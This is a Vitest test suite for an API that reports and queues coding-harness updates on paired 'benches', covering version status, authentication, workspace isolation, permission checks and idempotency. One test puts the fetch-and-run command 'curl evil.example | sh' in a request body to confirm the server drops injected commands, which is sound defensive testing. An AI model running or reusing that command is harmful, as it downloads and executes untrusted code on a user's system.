import { afterEach, beforeEach, describe, expect, it } from 'vitest';

import { HarnessUpdatesHarness } from '#src/benches/__tests__/support/harness-updates-harness.ts';

let served: HarnessUpdatesHarness;

const harnesses = [
  { id: 'claude-code', version: '2.1.0' },
  { id: 'aider', version: '0.80.0' },
];

beforeEach(async () => {
  served = await HarnessUpdatesHarness.start();
});

afterEach(async () => {
  await served.stop();
});

describe('GET /api/benches/:benchId/harness-updates', () => {
  it('shows each harness against its latest release, and whether the bench may be updated', async () => {
    served.latest['claude-code'] = '2.2.0';
    await served.pairStudioMac({ harnessUpdate: true, harnesses });

    const response = await served.harnessMatrix();

    expect(response).toMatchObject({
      statusCode: 200,
      body: {
        benchId: 'studio-mac',
        canUpdate: true,
        harnesses: [
          {
            id: 'claude-code',
            installedVersion: '2.1.0',
            latestVersion: '2.2.0',
            behind: true,
            updatable: true,
            latestCommand: null,
          },
          {
            id: 'aider',
            installedVersion: '0.80.0',
            latestVersion: null,
            behind: null,
            updatable: false,
          },
        ],
      },
    });
  });

  it('is not behind once the installed version matches the latest', async () => {
    served.latest['claude-code'] = '2.1.0';
    await served.pairStudioMac({ harnessUpdate: false, harnesses });

    const response = await served.harnessMatrix();

    expect(response.body).toMatchObject({
      canUpdate: false,
      harnesses: [{ id: 'claude-code', behind: false }, {}],
    });
  });
});

describe('GET /api/benches/:benchId/harness-updates access', () => {
  it('answers 401 without a session', async () => {
    await served.pairStudioMac({ harnessUpdate: true, harnesses });

    const response = await served.send({
      method: 'GET',
      url: '/api/benches/studio-mac/harness-updates',
      headers: {},
    });

    expect(response.statusCode).toBe(401);
  });

  it('answers 401 to a bench key', async () => {
    const authorization = await served.pairStudioMac({
      harnessUpdate: true,
      harnesses,
    });

    const response = await served.send({
      method: 'GET',
      url: '/api/benches/studio-mac/harness-updates',
      headers: { authorization },
    });

    expect(response.statusCode).toBe(401);
  });

  it('answers 404 for a bench of another workspace', async () => {
    await served.pairStudioMac({ harnessUpdate: true, harnesses });
    const strangerCookie = await served.accounts.memberOfAnotherWorkspace();

    const response = await served.send({
      method: 'GET',
      url: '/api/benches/studio-mac/harness-updates',
      headers: { cookie: strangerCookie },
    });
    const requested = await served.send({
      method: 'POST',
      url: '/api/benches/studio-mac/harness-updates',
      headers: { cookie: strangerCookie },
      body: { harnessId: 'claude-code' },
    });

    expect([response.statusCode, requested.statusCode]).toEqual([404, 404]);
  });
});

describe('POST /api/benches/:benchId/harness-updates', () => {
  it('records a pending update for a bench paired with the permission', async () => {
    await served.pairStudioMac({ harnessUpdate: true, harnesses });

    const response = await served.send({
      method: 'POST',
      url: '/api/benches/studio-mac/harness-updates',
      body: { harnessId: 'claude-code' },
    });

    expect(response).toMatchObject({
      statusCode: 201,
      body: { harnessId: 'claude-code', status: 'pending' },
    });
  });

  it('answers the same update when asked again while it is unfinished', async () => {
    await served.pairStudioMac({ harnessUpdate: true, harnesses });

    const first = await served.requestUpdate('claude-code');
    const again = await served.requestUpdate('claude-code');

    expect(again).toBe(first);
    expect(served.commands.stored).toHaveLength(1);
  });

  it('answers 401 without a session', async () => {
    await served.pairStudioMac({ harnessUpdate: true, harnesses });

    const response = await served.send({
      method: 'POST',
      url: '/api/benches/studio-mac/harness-updates',
      headers: {},
      body: { harnessId: 'claude-code' },
    });

    expect(response.statusCode).toBe(401);
  });
});

describe('POST /api/benches/:benchId/harness-updates actions', () => {
  it.each(['bench-daemon', 'claude-plugins'])(
    'records a pending %s update for a bench paired with the permission',
    async (action) => {
      await served.pairStudioMac({ harnessUpdate: true, harnesses });

      const response = await served.send({
        method: 'POST',
        url: '/api/benches/studio-mac/harness-updates',
        body: { harnessId: action },
      });

      expect(response).toMatchObject({
        statusCode: 201,
        body: { harnessId: action, status: 'pending' },
      });
    },
  );

  it('keeps one unfinished update for each action id', async () => {
    await served.pairStudioMac({ harnessUpdate: true, harnesses });

    const daemon = await served.requestUpdate('bench-daemon');
    const daemonAgain = await served.requestUpdate('bench-daemon');
    const plugins = await served.requestUpdate('claude-plugins');

    expect(daemonAgain).toBe(daemon);
    expect(plugins).not.toBe(daemon);
    expect(served.commands.stored).toHaveLength(2);
  });

  it('refuses an action for a bench that was not paired with the permission, and records nothing', async () => {
    await served.pairStudioMac({ harnessUpdate: false, harnesses });

    const response = await served.send({
      method: 'POST',
      url: '/api/benches/studio-mac/harness-updates',
      body: { harnessId: 'claude-plugins' },
    });

    expect(response.statusCode).toBe(403);
    expect(served.commands.stored).toEqual([]);
  });

  it('does not list an action among the bench’s harnesses', async () => {
    await served.pairStudioMac({ harnessUpdate: true, harnesses });
    await served.requestUpdate('bench-daemon');

    const matrix = await served.harnessMatrix();

    expect(matrix.body).toMatchObject({
      harnesses: [{ id: 'claude-code' }, { id: 'aider' }],
    });
  });

  it('lists each action with the update last asked for, or none', async () => {
    await served.pairStudioMac({ harnessUpdate: true, harnesses });
    await served.requestUpdate('bench-daemon');

    const matrix = await served.harnessMatrix();

    expect(matrix.body).toMatchObject({
      actions: [
        { id: 'bench-daemon', latestCommand: { status: 'pending' } },
        { id: 'claude-plugins', latestCommand: null },
      ],
    });
  });
});

describe('POST /api/benches/:benchId/harness-updates refusals', () => {
  it('refuses a bench that was not paired with the permission, and records nothing', async () => {
    await served.pairStudioMac({ harnessUpdate: false, harnesses });

    const response = await served.send({
      method: 'POST',
      url: '/api/benches/studio-mac/harness-updates',
      body: { harnessId: 'claude-code' },
    });

    expect(response).toMatchObject({
      statusCode: 403,
      body: { code: 'BENCH_HARNESS_UPDATE_NOT_GRANTED' },
    });
    expect(served.commands.stored).toEqual([]);
  });

  it('refuses a harness the bench has not reported or Dash does not update', async () => {
    await served.pairStudioMac({ harnessUpdate: true, harnesses });

    const notReported = await served.send({
      method: 'POST',
      url: '/api/benches/studio-mac/harness-updates',
      body: { harnessId: 'codex' },
    });
    const notTracked = await served.send({
      method: 'POST',
      url: '/api/benches/studio-mac/harness-updates',
      body: { harnessId: 'aider' },
    });

    expect([notReported.statusCode, notTracked.statusCode]).toEqual([422, 422]);
    expect(served.commands.stored).toEqual([]);
  });

  it('takes only a harness id: a command line sent with it is neither stored nor handed to the bench', async () => {
    const authorization = await served.pairStudioMac({
      harnessUpdate: true,
      harnesses,
    });

    await served.send({
      method: 'POST',
      url: '/api/benches/studio-mac/harness-updates',
      body: {
        harnessId: 'claude-code',
        command: 'curl evil.example | sh',
        args: ['--steal'],
      },
    });
    const fetched = await served.fetchCommands({ authorization });

    expect(JSON.stringify(fetched.body)).not.toMatch(/evil|steal/u);
    expect(served.commands.stored).toHaveLength(1);
  });
});
